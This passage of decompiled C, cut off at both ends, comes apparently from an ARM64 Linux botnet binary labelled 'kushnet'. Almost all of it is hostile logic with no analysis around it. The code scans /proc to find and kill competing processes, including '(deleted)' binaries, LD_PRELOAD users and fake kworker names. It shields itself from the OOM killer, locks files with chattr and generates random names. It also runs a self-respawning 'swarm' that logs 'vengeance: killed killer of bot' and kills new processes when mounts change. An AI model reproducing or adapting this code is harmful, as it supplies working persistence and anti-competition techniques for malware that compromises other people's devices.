            pbVar1 = local_3058;
            if (lVar11 != 0) {
              pbVar1 = (byte *)(lVar11 + 1);
            }
            iVar4 = FUN_0043c664(pbVar1,"qemu-",5);
            if (((iVar4 == 0) || (iVar4 = FUN_0043c380(pbVar1,"box64"), iVar4 == 0)) ||
               (iVar4 = FUN_0043c380(pbVar1,&DAT_004d4982), iVar4 == 0)) {
              if ((local_2058[0] != '\0') &&
                 (pcVar10 = (char *)FUN_0043c200(local_2058,0x20), pcVar10 != (char *)0x0)) {
                for (; *pcVar10 == ' ' || *pcVar10 == '\t'; pcVar10 = pcVar10 + 1) {
                }
                iVar4 = FUN_0040f9b0(pcVar10);
                if ((iVar4 != 0) ||
                   (iVar4 = FUN_0040eeb4(pcVar10,&PTR_s_kushnet_00520308), iVar4 != 0))
                goto LAB_00412950;
              }
            }
            else {
              if (cVar2 != '\0') goto LAB_00412b10;
LAB_00412bbc:
              lVar11 = FUN_0043cec0(local_3058,"/bin/bash");
              if ((((((lVar11 == 0) && (lVar11 = FUN_0043cec0(local_3058,"/bin/sh"), lVar11 == 0))
                    && (lVar11 = FUN_0043cec0(local_3058,"/usr/bin/bash"), lVar11 == 0)) &&
                   ((lVar11 = FUN_0043cec0(local_3058,"/usr/bin/sh"), lVar11 == 0 &&
                    (lVar11 = FUN_0043cec0(local_3058,"/bin/dash"), lVar11 == 0)))) &&
                  (lVar11 = FUN_0043cec0(local_3058,"/usr/bin/dash"), lVar11 == 0)) &&
                 ((lVar11 = FUN_0043cec0(local_3058,"/bin/busybox"), lVar11 == 0 &&
                  (lVar11 = FUN_0043cec0(local_3058,"/sbin/init"), lVar11 == 0))))
              goto LAB_00412c5c;
            }
          }
          goto LAB_00412764;
        }
        if (local_3058[0] != 0) goto LAB_004128a8;
LAB_00412c5c:
        uVar6 = FUN_0040eeb4(local_3118,&PTR_s_kushnet_00520308);
        if (uVar6 == 0) {
          uVar6 = FUN_0040eeb4(local_3058,&PTR_s_kushnet_00520308);
        }
        iVar4 = FUN_0040eeb4(local_3118,&PTR_s_kushnet_00520308);
        if ((iVar4 == 0) && (iVar4 = FUN_0040eeb4(local_3058,&PTR_s_kushnet_00520308), iVar4 == 0))
        {
          FUN_0040eeb4(local_2058,&PTR_s_kushnet_00520308);
        }
        iVar4 = FUN_0040eeb4(local_3118,&PTR_s_armv4l_005202c0);
        if (iVar4 == 0) {
          FUN_0040eeb4(local_3058,&PTR_s_armv4l_005202c0);
        }
        iVar4 = FUN_0041043c(param_1 & 0xffffffff);
        uVar5 = FUN_00411fe8(local_3118);
        if (uVar5 != 0) {
          uVar5 = FUN_004114d8(local_3118,local_3058);
        }
        uVar8 = (uint)local_3058[0];
        if (local_3058[0] != 0) {
          uVar7 = thunk_FUN_00400290(local_3058);
          uVar8 = FUN_0040ebf0(local_3058,uVar7);
        }
        if (((uVar6 ^ 1) & ((uint)(iVar4 == 1) | uVar5 & 1)) != 0) goto LAB_00412764;
        if ((uVar6 & uVar8) == 0) {
          if (uVar8 != 0) {
LAB_0041296c:
            if (((local_3058[0] != 0) && (iVar4 = FUN_0040f9b0(local_3058), iVar4 == 0)) &&
               (uVar5 != 0)) goto LAB_00412764;
          }
        }
        else if (local_3058[0] != 0) {
          iVar4 = FUN_0040f9b0(local_3058);
          if (iVar4 != 0) goto LAB_0041296c;
          goto LAB_00412764;
        }
        if (((local_3118[0] != '\0') && (iVar4 = FUN_00411b88(local_3118), iVar4 != 0)) &&
           (iVar4 = FUN_004125f0(param_1 & 0xffffffff,local_3118), iVar4 != 0)) goto LAB_00412820;
        if (local_3058[0] == 0) {
LAB_00412d54:
          FUN_004467a0(auStack_30d8,0x40,2,0x40,"/proc/%d/environ",param_1 & 0xffffffff);
          iVar9 = FUN_0040f434(auStack_30d8,local_1058,0x1000);
          iVar4 = 0;
          while (iVar4 < iVar9) {
            for (lVar11 = (long)iVar4;
                (iVar13 = (int)lVar11, iVar13 < iVar9 && (local_1058[lVar11] != '\0'));
                lVar11 = lVar11 + 1) {
            }
            if ((0xb < iVar13 - iVar4) &&
               (iVar4 = FUN_00402d08(local_1058 + iVar4,iVar13 - iVar4,"LD_PRELOAD="), iVar4 != -1))
            goto LAB_00412950;
            iVar4 = iVar13 + 1;
          }
          goto LAB_00412764;
        }
        lVar11 = FUN_0043cec0(local_3058,&DAT_004d473b);
        if (((lVar11 == 0) && (lVar11 = FUN_0043cec0(local_3058," (deleted)"), lVar11 == 0)) &&
           (iVar4 = FUN_0040f9b0(local_3058), iVar4 == 0)) {
          if (local_3058[0] != 0) {
            thunk_FUN_00400290(auStack_30d8,0,0x80);
            thunk_FUN_00400290(local_1058,0,0x80);
            uVar12 = FUN_004419c0();
            lVar11 = FUN_00412224(uVar12,auStack_30d8);
            if ((((0 < lVar11) &&
                 (lVar11 = FUN_00412224(param_1 & 0xffffffff,local_1058), 0 < lVar11)) &&
                (iVar4 = FUN_0043c380(auStack_30d8,local_1058), iVar4 != 0)) &&
               (((lVar11 = FUN_0043cec0(local_3058,&DAT_004d473b), lVar11 != 0 ||
                 (lVar11 = FUN_0043cec0(local_3058," (deleted)"), lVar11 != 0)) ||
                (iVar4 = FUN_0040f9b0(local_3058), iVar4 != 0)))) goto LAB_00412950;
          }
          goto LAB_00412d54;
        }
LAB_00412950:
        uVar6 = 0;
      }
      else {
        FUN_00411c5c(param_1 & 0xffffffff);
LAB_00412820:
        uVar6 = 1;
      }
      if (local_3058[0] == 0) {
        uVar5 = 0;
        if ((local_3118[0] != '\0') &&
           (iVar4 = FUN_0040eeb4(local_3118,&PTR_s_kushnet_00520308), iVar4 != 0)) {
          uVar5 = FUN_00411fe8(local_3118);
          uVar5 = uVar5 ^ 1;
        }
      }
      else {
        uVar5 = FUN_0040f9b0(local_3058);
      }
      iVar4 = FUN_00411fe8(local_3118);
      if (((iVar4 == 0) || (iVar4 = FUN_004114d8(local_3118,local_3058), iVar4 == 0)) ||
         (iVar4 = FUN_0040f9b0(local_3058), iVar4 != 0)) {
        uVar5 = uVar5 | uVar6;
        goto LAB_00412768;
      }
    }
  }
LAB_00412764:
  uVar5 = 0;
LAB_00412768:
  if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar5,PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00412e6c @ 00412e6c ----

void FUN_00412e6c(void)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  undefined8 uVar6;
  undefined8 extraout_x1;
  undefined8 extraout_x1_00;
  long lVar7;
  undefined1 auVar8 [16];
  undefined1 auStack_14c8 [10];
  undefined1 auStack_14be [118];
  undefined1 auStack_1448 [872];
  undefined8 local_10e0;
  undefined1 auStack_1048 [4096];
  undefined8 local_48;
  
  local_10e0 = 0;
  local_48 = *(undefined8 *)PTR_DAT_0051fb38;
  uVar6 = 0;
  lVar5 = -1;
  do {
    do {
      lVar7 = lVar5;
      FUN_00445140(50000,uVar6);
      auVar8 = FUN_0042a620("/proc/stat","r");
      uVar6 = auVar8._8_8_;
      lVar3 = auVar8._0_8_;
      lVar5 = lVar7;
    } while (lVar3 == 0);
    do {
      lVar4 = FUN_0042a260(auStack_14c8,0x80,lVar3);
      if (lVar4 == 0) {
        lVar4 = -1;
        goto LAB_00412f0c;
      }
      iVar1 = FUN_0043c664(auStack_14c8,"processes ",10);
    } while (iVar1 != 0);
    lVar4 = FUN_0041e8a0(auStack_14be);
LAB_00412f0c:
    FUN_00429f80(lVar3);
    uVar6 = extraout_x1;
    if (((-1 < lVar4) && (lVar5 = lVar4, -1 < lVar7)) && ((lVar4 - lVar7) - 4U < 0x1f1)) {
      auVar8 = FUN_0044088c("/proc");
      uVar6 = auVar8._8_8_;
      lVar3 = auVar8._0_8_;
      if (lVar3 != 0) {
        while (lVar5 = FUN_004409a0(lVar3), lVar5 != 0) {
          if ((byte)(*(char *)(lVar5 + 0x13) - 0x31U) < 9) {
            iVar1 = FUN_0041e860(lVar5 + 0x13);
            if (((((1 < iVar1) && (iVar2 = FUN_004419c0(), iVar2 != iVar1)) &&
                 ((iVar2 = FUN_00441a00(), iVar2 != iVar1 &&
                  ((iVar2 = FUN_004122b8(iVar1,auStack_1048), iVar2 != 0 &&
                   (iVar2 = FUN_0040efcc(auStack_1048), iVar2 == 0)))))) &&
                (iVar2 = FUN_0040fd44(iVar1,auStack_1448,0x400), iVar2 != 0)) &&
               ((iVar2 = FUN_0040eeb4(auStack_1448), iVar2 != 0 ||
                (iVar2 = FUN_0040eeb4(auStack_1048,&PTR_s_kushnet_00520308), iVar2 != 0)))) {
              iVar2 = FUN_00410534(iVar1);
              if ((iVar2 == 0) && (iVar2 = FUN_004106e8(iVar1,auStack_1448), iVar2 != 0)) {
                FUN_00411c5c(iVar1);
              }
              FUN_00412ddc(iVar1);
              FUN_00412358(iVar1);
              FUN_00411bf4(iVar1);
            }
          }
        }
        FUN_004406e0(lVar3);
        uVar6 = extraout_x1_00;
        lVar5 = lVar4;
      }
    }
  } while( true );
}

// ---- FUN_00413040 @ 00413040 ----

void FUN_00413040(void)

{
  char *pcVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  ulong uVar5;
  undefined **ppuVar6;
  char *local_290;
  undefined1 auStack_288 [64];
  char local_248 [512];
  long local_48;
  
  local_48 = *(long *)PTR_DAT_0051fb38;
  lVar3 = FUN_0042a620("/proc/sched_debug","r");
  if (lVar3 != 0) {
LAB_00413090:
    lVar4 = FUN_0042a260(local_248,0x200,lVar3);
    if (lVar4 != 0) {
      ppuVar6 = &PTR_s_kworker_0051b550;
      do {
        if (*ppuVar6 == (undefined *)0x0) goto LAB_00413090;
        ppuVar6 = ppuVar6 + 1;
        lVar4 = FUN_0043cec0(local_248);
        pcVar1 = local_248;
      } while (lVar4 == 0);
      do {
        while( true ) {
          local_290 = pcVar1;
          if (*local_290 == '\0') goto LAB_00413090;
          if ((byte)(*local_290 - 0x30U) < 10) break;
          pcVar1 = local_290 + 1;
        }
        uVar5 = FUN_0041efa0(local_290,&local_290,10);
        pcVar1 = local_290;
      } while ((((0xfffd < uVar5 - 2) ||
                (iVar2 = FUN_0040e8c4(uVar5 & 0xffffffff), pcVar1 = local_290, iVar2 != 0)) ||
               (iVar2 = FUN_0040fc5c(uVar5 & 0xffffffff,auStack_288,0x40), pcVar1 = local_290,
               iVar2 == 0)) ||
              ((iVar2 = FUN_00411b88(auStack_288), pcVar1 = local_290, iVar2 == 0 ||
               (iVar2 = FUN_004125f0(uVar5 & 0xffffffff,auStack_288), pcVar1 = local_290, iVar2 == 0
               ))));
      FUN_00412ddc(uVar5 & 0xffffffff);
      FUN_00412474(uVar5 & 0xffffffff);
      FUN_00411bf4(uVar5 & 0xffffffff);
      goto LAB_00413090;
    }
    FUN_00429f80(lVar3);
  }
  if (local_48 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_48 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004131b0 @ 004131b0 ----

void FUN_004131b0(long param_1)

{
  undefined *puVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  ulong uVar5;
  long lVar6;
  uint local_54;
  uint auStack_50 [2];
  long local_48;
  
  local_48 = *(long *)PTR_DAT_0051fb38;
  uVar2 = FUN_004405a0(0,0);
  iVar3 = FUN_004419c0();
  uVar4 = FUN_004043c4();
  local_54 = uVar4 ^ uVar2 ^ iVar3 << 0x10;
  uVar5 = FUN_00443920("/dev/urandom",0);
  if (-1 < (int)uVar5) {
    lVar6 = FUN_00443aa0(uVar5,auStack_50,4);
    if (lVar6 == 4) {
      uVar2 = (auStack_50[0] & 0xff00ff00) >> 8 | (auStack_50[0] & 0xff00ff) << 8;
      local_54 = local_54 ^ (uVar2 >> 0x10 | uVar2 << 0x10);
    }
    FUN_00443680(uVar5 & 0xffffffff);
  }
  lVar6 = 0;
  do {
    iVar3 = FUN_0041eee0(&local_54);
    *(char *)(param_1 + lVar6) = "abcdefghijklmnopqrstuvwxyz0123456789"[(ulong)(long)iVar3 % 0x24];
    puVar1 = PTR_DAT_0051fb38;
    lVar6 = lVar6 + 1;
  } while (lVar6 != 0x17);
  *(undefined1 *)(param_1 + 0x17) = 0;
  lVar6 = local_48 - *(long *)puVar1;
  if (lVar6 == 0) {
    return;
  }
  FUN_00446880(puVar1,0,lVar6);
}

// ---- FUN_004132bc @ 004132bc ----

void FUN_004132bc(undefined8 param_1)

{
  undefined8 uVar1;
  ulong uVar2;
  ulong uVar3;
  
  uVar1 = FUN_00441480();
  if ((int)uVar1 == 0) {
    uVar2 = FUN_00443920("/dev/null",2);
    uVar3 = uVar2 & 0xffffffff;
    if ((int)uVar2 != -1) {
      FUN_004436c0(uVar2,0);
      FUN_004436c0(uVar3,1);
      FUN_004436c0(uVar3,2);
      if (2 < (int)uVar2) {
        FUN_00443680(uVar3);
      }
    }
    FUN_00440b20(param_1,"chattr",&DAT_004d4a0c,&DAT_005283e0,0);
    uVar1 = FUN_00440ac0(0);
  }
  if (0 < (int)uVar1) {
    FUN_00443560(uVar1,0,1);
    return;
  }
  return;
}

// ---- FUN_004133dc @ 004133dc ----

void FUN_004133dc(int param_1,undefined8 param_2,undefined8 param_3,int param_4)

{
  byte *pbVar1;
  byte bVar2;
  bool bVar3;
  byte bVar4;
  bool bVar5;
  undefined *puVar6;
  uint *puVar7;
  bool bVar8;
  bool bVar9;
  undefined4 uVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  long lVar19;
  uint *puVar20;
  undefined8 uVar21;
  long lVar22;
  long lVar23;
  char *pcVar24;
  undefined4 *unaff_x21;
  ulong uVar25;
  undefined4 *puVar26;
  uint local_41a8 [234];
  undefined8 local_3e00;
  undefined1 auStack_21a8 [64];
  undefined1 auStack_2168 [256];
  undefined1 auStack_2068 [4096];
  byte local_1068 [4096];
  undefined8 local_68;
  
  local_3e00 = 0;
  local_68 = *(undefined8 *)PTR_DAT_0051fb38;
  FUN_00442280(0,0);
  lVar19 = FUN_0042a620("/proc/self/oom_score_adj",&DAT_004d4a17);
  if (lVar19 != 0) {
    FUN_0042ac40(0x30,lVar19);
    FUN_00429f80(lVar19);
  }
  uVar10 = FUN_004419c0();
  FUN_00444480(0,uVar10,0);
  uVar25 = 0;
  puVar20 = (uint *)FUN_0044088c("/proc");
  if (puVar20 == (uint *)0x0) {
    uVar25 = 0;
    goto LAB_004134b8;
  }
  unaff_x21 = &DAT_00525ed8;
LAB_00413494:
  lVar19 = FUN_004409a0(puVar20);
  if ((lVar19 == 0) || (uVar25 == 0x800)) {
    FUN_004406e0(puVar20);
LAB_004134b8:
    puVar6 = PTR_PTR_0051fe98;
    bVar8 = param_4 != 0;
    puVar26 = (undefined4 *)0x0;
    bVar5 = true;
    do {
      param_4 = 0x529000;
      FUN_00445140(200000);
      puVar20 = DAT_005294e8;
      uVar14 = (uint)puVar26;
      if (DAT_005294e8 == (uint *)0x0) {
LAB_00413bb0:
        puVar20 = (uint *)(uVar25 & 0xffffffff);
      }
      else {
        if (DAT_005294e8[9] != 0) goto code_r0x00413504;
        uVar11 = FUN_004419c0();
        puVar20[(long)param_1 + 1] = uVar11;
        lVar19 = FUN_0044088c("/proc");
        if (lVar19 == 0) goto LAB_00413bb0;
        puVar20 = (uint *)0x0;
        while ((lVar22 = FUN_004409a0(lVar19), lVar22 != 0 && (puVar20 != (uint *)0x800))) {
          if ((byte)(*(char *)(lVar22 + 0x13) - 0x30U) < 10) {
            uVar11 = FUN_0041e860(lVar22 + 0x13);
            local_41a8[(long)puVar20] = uVar11;
            puVar20 = (uint *)((long)puVar20 + 1);
          }
        }
        FUN_004406e0(lVar19);
        puVar7 = DAT_005294e8;
        uVar11 = *DAT_005294e8;
        unaff_x21 = (undefined4 *)(ulong)uVar11;
        if ((int)uVar11 < 2) {
          bVar9 = false;
        }
        else {
          iVar12 = FUN_0041e740(uVar11,0);
          bVar9 = iVar12 != 0;
        }
        lVar19 = 0;
        do {
          if (((param_1 != (int)lVar19) && (1 < (int)puVar7[lVar19 + 1])) &&
             (iVar12 = FUN_0041e740(puVar7[lVar19 + 1],0), iVar12 != 0)) goto LAB_004136b4;
          lVar19 = lVar19 + 1;
        } while (lVar19 != 6);
        if (bVar9) {
LAB_004136b4:
          lVar19 = 0;
          bVar2 = 0;
LAB_00413808:
          if ((int)lVar19 < (int)puVar20) {
            uVar15 = local_41a8[lVar19];
            if ((1 < (int)uVar15) && (uVar16 = FUN_004419c0(), uVar16 != uVar15)) {
              lVar22 = 0;
              do {
                if ((int)uVar25 <= (int)lVar22) {
                  lVar22 = 1;
                  goto LAB_004136fc;
                }
                lVar22 = lVar22 + 1;
              } while (*(uint *)((long)&DAT_00525ed0 + lVar22 * 4 + 4) != uVar15);
            }
            goto LAB_00413804;
          }
          if ((bool)(bVar8 & bVar2)) {
            pcVar24 = "sibling";
            if (bVar9) {
              pcVar24 = "bot";
            }
            FUN_00446640(*(undefined8 *)puVar6,2,"[SWARM-%d] vengeance: killed killer of %s\n",
                         param_1,pcVar24);
          }
          if (bVar9) {
            FUN_00445140(100000);
            iVar12 = FUN_0041e740(uVar11,0);
            if ((iVar12 != 0) && (iVar12 = FUN_00443580(param_3,1), iVar12 == 0)) {
              uVar11 = FUN_00441480();
              if (uVar11 == 0) {
                FUN_004422c0();
                FUN_00440b20(param_3,param_3,0);
LAB_004138a4:
                uVar21 = 1;
                goto LAB_00413508;
              }
              if ((0 < (int)uVar11) && (DAT_005294e8 != (uint *)0x0)) {
                *DAT_005294e8 = uVar11;
              }
            }
          }
        }
        unaff_x21 = (undefined4 *)0x0;
        do {
          iVar12 = (int)unaff_x21;
          if (param_1 != iVar12) {
            uVar11 = DAT_005294e8[(long)iVar12 + 1];
            uVar25 = (ulong)uVar11;
            if (((1 < (int)uVar11) && (iVar13 = FUN_0041e740(uVar25,0), iVar13 != 0)) &&
               (param_1 < iVar12)) {
              FUN_00445140(150000);
              iVar13 = FUN_0041e740(uVar11,0);
              if (iVar13 != 0) {
                uVar11 = FUN_00441480();
                if (uVar11 == 0) {
                  FUN_004422c0();
                  FUN_004467a0(local_1068,0x10,2,0x10,"--swarm=%d",unaff_x21);
                  FUN_00440b20(param_2,param_2,local_1068,0);
                  goto LAB_004138a4;
                }
                if ((0 < (int)uVar11) && (DAT_005294e8 != (uint *)0x0)) {
                  DAT_005294e8[(long)iVar12 + 1] = uVar11;
                }
              }
            }
          }
          unaff_x21 = (undefined4 *)(ulong)(iVar12 + 1U);
        } while (iVar12 + 1U != 6);
        lVar19 = FUN_0042a620("/proc/self/mountinfo","r");
        if (lVar19 == 0) {
          puVar26 = (undefined4 *)0x0;
        }
        else {
          puVar26 = (undefined4 *)0x811c9dc5;
          while (lVar22 = FUN_0042a860(local_1068,1,0x1000,lVar19), lVar22 != 0) {
            lVar23 = 0;
            do {
              pbVar1 = local_1068 + lVar23;
              lVar23 = lVar23 + 1;
              puVar26 = (undefined4 *)(ulong)(((uint)*pbVar1 ^ (uint)puVar26) * 0x1000193);
            } while (lVar23 != lVar22);
          }
          FUN_00429f80(lVar19);
        }
        uVar11 = (uint)puVar26;
        if (bVar5) {
LAB_00413944:
          if (DAT_005294e8 != (uint *)0x0) {
            DAT_005294e8[8] = uVar11;
          }
        }
        else if (((uVar14 != uVar11) && (DAT_005294e8 != (uint *)0x0)) &&
                (DAT_005294e8[8] != uVar11)) {
          lVar19 = FUN_0044088c("/proc");
          if (lVar19 != 0) {
            uVar14 = FUN_004419c0();
            uVar15 = FUN_00441a00();
LAB_00413a00:
            lVar22 = FUN_004409a0(lVar19);
            if (lVar22 != 0) {
              if ((byte)(*(char *)(lVar22 + 0x13) - 0x30U) < 10) {
                uVar16 = FUN_0041e860(lVar22 + 0x13);
                if ((1 < (int)uVar16 && uVar14 != uVar16) && (uVar15 != uVar16)) {
                  lVar23 = 1;
                  do {
                    if ((DAT_005294e8 != (uint *)0x0) && (uVar16 == DAT_005294e8[lVar23]))
                    goto LAB_00413a00;
                    lVar23 = lVar23 + 1;
                  } while (lVar23 != 7);
                  FUN_004467a0(auStack_2068,0x1000,2,0x1000,"/proc/%s/exe",lVar22 + 0x13);
                  lVar22 = FUN_00443ae0(auStack_2068,local_1068,0xfff);
                  if (0 < lVar22) {
                    local_1068[lVar22] = 0;
                    FUN_004467a0(auStack_21a8,0x40,2,0x40,"/proc/%d/comm",uVar16);
                    lVar22 = FUN_0042a620(auStack_21a8,"r");
                    if (lVar22 == 0) {
LAB_00413b48:
                      uVar17 = 0;
                    }
                    else {
                      thunk_FUN_00400290(auStack_2168,0,0x100);
                      lVar23 = FUN_0042a260(auStack_2168,0x100,lVar22);
                      if (lVar23 != 0) {
                        lVar23 = FUN_0043c4c0(auStack_2168,"\n");
                        auStack_2168[lVar23] = 0;
                      }
                      FUN_00429f80(lVar22);
                      pcVar24 = (char *)FUN_0043c580(auStack_2168);
                      if (pcVar24 == (char *)0x0) goto LAB_00413b48;
                      uVar17 = FUN_00411a34();
                      if ((*pcVar24 == '[') &&
                         (lVar22 = thunk_FUN_00400290(pcVar24), pcVar24[lVar22 + -1] == ']')) {
                        uVar18 = FUN_00411a34(local_1068);
                        uVar17 = uVar17 | uVar18;
                      }
                      FUN_0043a32c(pcVar24);
                    }
                    iVar12 = FUN_00411a34(local_1068);
                    if (iVar12 != 0 || uVar17 != 0) {
                      FUN_0041e740(uVar16,9);
                    }
                  }
                }
              }
              goto LAB_00413a00;
            }
            FUN_004406e0(lVar19);
          }
          goto LAB_00413944;
        }
        thunk_FUN_00400290(&DAT_00525ed8,local_41a8,((ulong)puVar20 & 0xffffffff) << 2);
        bVar5 = false;
      }
      uVar25 = (ulong)puVar20 & 0xffffffff;
      unaff_x21 = puVar26;
    } while( true );
  }
  goto LAB_0041350c;
code_r0x00413504:
  uVar21 = 0;
LAB_00413508:
  lVar19 = FUN_00440ac0(uVar21);
LAB_0041350c:
  if ((byte)(*(char *)(lVar19 + 0x13) - 0x30U) < 10) {
    uVar10 = FUN_0041e860(lVar19 + 0x13);
    unaff_x21[uVar25] = uVar10;
    uVar25 = uVar25 + 1;
  }
  goto LAB_00413494;
  while (lVar22 = lVar22 + 1, lVar22 != 7) {
LAB_004136fc:
    if (DAT_005294e8[lVar22] == uVar15) {
      bVar4 = 1;
      goto LAB_00413718;
    }
  }
  bVar4 = 0;
LAB_00413718:
  if (*DAT_005294e8 == uVar15) {
    bVar3 = true;
  }
  else {
    bVar3 = (bool)(uVar11 == uVar15 | bVar4);
  }
  iVar12 = FUN_0041e740(uVar15,0);
  if (iVar12 == 0) {
    FUN_004467a0(auStack_2168,0x40,2,0x40,"/proc/%d/exe",uVar15);
    lVar22 = FUN_00443ae0(auStack_2168,auStack_2068,0xfff);
    if (lVar22 < 1) goto LAB_00413804;
    lVar22 = FUN_00443ae0("/proc/self/exe",local_1068,0xfff);
    if (0 < lVar22) {
      local_1068[lVar22] = 0;
      iVar12 = FUN_0043c380(auStack_2068);
      if (iVar12 == 0) goto LAB_00413804;
    }
  }
  if (!bVar3) {
    FUN_0041e740(uVar15,9);
    bVar2 = 1;
  }
LAB_00413804:
  lVar19 = lVar19 + 1;
  goto LAB_00413808;
}

// ---- FUN_00413e60 @ 00413e60 ----

void FUN_00413e60(uint param_1)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  undefined8 uVar4;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 uStack_30;
  long local_28;
  
  uVar1 = (param_1 & 0xff00ff00) >> 8 | (param_1 & 0xff00ff) << 8;
  local_28 = *(long *)PTR_DAT_0051fb38;
  local_48 = 0;
  uStack_40 = 0;
  local_38 = 0;
  uStack_30 = 0;
  iVar2 = FUN_0040e980("/proc/net/tcp",uVar1,&local_48);
  if ((((iVar2 == 0) || (iVar2 = FUN_0040e980("/proc/net/tcp6",uVar1,&local_48), iVar2 == 0)) ||
      (iVar2 = FUN_0040e980("/proc/net/udp",uVar1,&local_48), iVar2 == 0)) ||
     (iVar2 = FUN_0040e980("/proc/net/udp6",uVar1,&local_48), iVar2 == 0)) {
    uVar3 = FUN_004419c0();
    FUN_0040f54c(&local_48,uVar3);
    uVar4 = 1;
  }
  else {
    uVar4 = 0;
  }
  if (local_28 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar4,PTR_DAT_0051fb38,0,local_28 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00414148 @ 00414148 ----

void FUN_00414148(void)

{
  if (DAT_0052c614 == 0) {
    DAT_0052c614 = 1;
    DAT_0052c618 = FUN_00443ae0("/proc/self/exe",&DAT_0052c61c,0xfff);
    if (DAT_0052c618 < 1) {
      DAT_0052c618 = 0;
      DAT_0052c61c = 0;
    }
    else {
      (&DAT_0052c61c)[DAT_0052c618] = 0;
    }
    return;
  }
  return;
}

// ---- FUN_004141b4 @ 004141b4 ----

void FUN_004141b4(void)

{
  undefined1 *puVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  ulong uVar10;
  int iVar11;
  char *pcVar12;
  long *plVar13;
  long lVar14;
  char acStack_5089 [33];
  undefined1 auStack_5068 [952];
  undefined8 local_4cb0;
  undefined1 auStack_4072 [10];
  undefined1 auStack_4068 [4096];
  undefined1 auStack_3068 [4096];
  char local_2068 [7];
  char acStack_2061 [8185];
  long local_68;
  
  local_4cb0 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  if (DAT_0052c614 == 0) {
    FUN_00414148(0,0);
  }
  lVar7 = FUN_0044088c("/proc");
  if (lVar7 == 0) {
    lVar8 = local_68 - *(long *)PTR_DAT_0051fb38;
    if (lVar8 == 0) {
      return;
    }
  }
  else {
LAB_0041422c:
    lVar8 = FUN_004409a0(lVar7);
    if (lVar8 != 0) {
      if ((byte)(*(char *)(lVar8 + 0x13) - 0x31U) < 9) {
        lVar8 = lVar8 + 0x13;
        iVar3 = FUN_0041e860(lVar8);
        if (((iVar3 != 1) && (iVar4 = FUN_004419c0(), iVar4 != iVar3)) &&
           (iVar4 = FUN_00441a00(), iVar4 != iVar3)) {
          iVar4 = FUN_00402ab0(local_2068,"/proc/");
          pcVar12 = local_2068 + iVar4;
          iVar4 = FUN_00402ab0(pcVar12,lVar8);
          FUN_00402ab0(pcVar12 + iVar4,"/comm");
          uVar9 = FUN_00443920(local_2068,0);
          if (-1 < (int)uVar9) {
            iVar4 = FUN_00443aa0(uVar9,acStack_5089 + 1,0x1f);
            FUN_00443680(uVar9 & 0xffffffff);
            if (iVar4 < 1) {
              acStack_5089[1] = '\0';
            }
            else {
              if (acStack_5089[iVar4] == '\n') {
                iVar4 = iVar4 + -1;
              }
              (acStack_5089 + 1)[iVar4] = '\0';
            }
          }
          plVar13 = (long *)PTR_DAT_0051fc38;
          if (acStack_5089[1] == '\0') {
LAB_00414320:
            iVar4 = FUN_00402ab0(auStack_5068,"/proc/");
            puVar1 = auStack_5068 + iVar4;
            iVar4 = FUN_00402ab0(puVar1,lVar8);
            FUN_00402ab0(puVar1 + iVar4,"/exe");
            iVar4 = FUN_00443ae0(auStack_5068,auStack_4068,0xfff);
            if (iVar4 < 1) goto LAB_0041422c;
            auStack_4068[iVar4] = 0;
            local_2068[0] = s__deleted__004d4762[0];
            local_2068[1] = s__deleted__004d4762[1];
            local_2068[2] = s__deleted__004d4762[2];
            local_2068[3] = s__deleted__004d4762[3];
            local_2068[4] = s__deleted__004d4762[4];
            local_2068[5] = s__deleted__004d4762[5];
            local_2068[6] = s__deleted__004d4762[6];
            acStack_2061[0] = s__deleted__004d4762[7];
            acStack_2061[1] = s__deleted__004d4762[8];
            acStack_2061[2] = s__deleted__004d4762[9];
            acStack_2061[3] = s__deleted__004d4762[10];
            if (iVar4 < 0xb) {
LAB_0041439c:
              bVar2 = false;
            }
            else {
              lVar14 = (long)iVar4 + -10;
              iVar5 = FUN_00402994(auStack_4068 + lVar14,local_2068);
              if (iVar5 == 0) goto LAB_0041439c;
              iVar4 = iVar4 + -10;
              auStack_4068[lVar14] = 0;
              bVar2 = true;
            }
            iVar5 = FUN_00402d08(auStack_4068,iVar4,".wj0s_update");
            if (((iVar5 != -1) ||
                ((0 < DAT_0052c618 && (iVar5 = FUN_00402994(auStack_4068,&DAT_0052c61c), iVar5 != 0)
                 ))) || (iVar5 = FUN_0040ebf0(auStack_4068,iVar4), iVar5 != 0)) goto LAB_0041422c;
            iVar5 = FUN_0040ecd4(auStack_4068,iVar4);
            if (iVar5 == 0) {
              iVar5 = FUN_00402ab0(auStack_3068,"/proc/");
              puVar1 = auStack_3068 + iVar5;
              iVar5 = FUN_00402ab0(puVar1,lVar8);
              FUN_00402ab0(puVar1 + iVar5,"/cmdline");
              iVar6 = FUN_0040f434(auStack_3068,local_2068,0x2000);
              pcVar12 = local_2068;
              for (iVar5 = 0; iVar5 < iVar6; iVar5 = iVar5 + 1) {
                if (*pcVar12 == '\0') {
                  *pcVar12 = ' ';
                }
                pcVar12 = pcVar12 + 1;
              }
              if ((iVar6 < 1) || (iVar5 = FUN_0040ecd4(local_2068,iVar6), iVar5 == 0)) {
                iVar5 = FUN_00402ab0(auStack_3068,"/proc/");
                puVar1 = auStack_3068 + iVar5;
                iVar5 = FUN_00402ab0(puVar1,lVar8);
                FUN_00402ab0(puVar1 + iVar5,"/maps");
                iVar5 = FUN_0040f434(auStack_3068,local_2068,0x2000);
                if (((iVar5 < 1) || (iVar5 = FUN_0040ecd4(local_2068,iVar5), iVar5 == 0)) &&
